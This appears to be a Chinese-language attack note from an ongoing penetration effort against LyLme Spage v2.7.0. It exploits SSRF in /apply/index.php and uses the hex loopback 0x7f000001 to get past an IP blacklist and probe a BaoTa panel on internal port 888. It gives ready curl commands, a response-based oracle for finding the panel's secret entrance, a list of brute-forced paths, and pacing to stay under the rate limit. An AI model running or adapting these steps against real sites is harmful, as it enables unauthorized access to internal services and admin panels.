# LyLme /apply SSRF 环回视角：888 端口路径级差分 oracle

## 前置条件
- 目标 LyLme Spage v2.7.0 站点在线，/apply/index.php 存在
- 环回原语 0x7f000001 可绕过字符串级 IP 黑名单（见条目 2533）
- 接口限流 5次/60s，请求间隔 ≥13s

## 原理
经 SSRF 环回访问 888（本例为宝塔 nginx），存在路径级差分：
- 根路径 `/`（含任意查询串）→ HTTP 403 + title "403 Forbidden"
- 未知子路径 → HTTP 404 请求失败
- 真实安全入口（随机串）→ code:200 + title ≠ "403 Forbidden"

外网直连 888 是全路径统一 403(146B) 无差分（finding 2604），环回视角才有此 oracle，故 SSRF 环回是唯一可用视角。

## 复现命令
```
# 根路径：200 + title 403 Forbidden
curl -s --noproxy '*' 'http://TARGET/apply/index.php?url=http://0x7f000001:888/'

# 根路径带查询串：仍 200 + 403 title
curl -s --noproxy '*' 'http://TARGET/apply/index.php?url=http://0x7f000001:888/?a=1'

# 未知子路径：404 请求失败（判据的另一侧）
curl -s --noproxy '*' 'http://TARGET/apply/index.php?url=http://0x7f000001:888/phpmyadmin/'
```

## 判据（安全入口命中形态）
`{"code":200, "title":"非 403 Forbidden 的任何值"}` → 命中真实入口（宝塔安全入口为随机串）

## 已测 0 命中的字典（33 条，勿重复）
phpmyadmin / phpMyAdmin / pma / PMA / sql / db / mysqladmin / myadmin / adminer / adminer.php / tools/setup / login / admin / btpanel / panel / safe / safe_entrance / static / favicon.ico / index.html / index.php / api / upload / public / mysql / database / tool 等 → 全部 404。

## 失败/边界常见原因
1. 5次/60s 限流：连续请求会失败，间隔 ≥13s
2. 字典验证期望值趋零：入口是随机串，字典路线不可行——仅当拿到入口线索（泄露的入口串/配置）后本 oracle 才有用
3. 外网直连没有差分（统一 403），必须走环回原语
4. title 为空 + code 404 = 端口关闭或非预期，先对照关闭端口校准

## 结论
本 oracle 价值：拿到入口串后可离线/限流友好地验证入口有效性；盲扫无意义。888 线在无入口线索前关闭。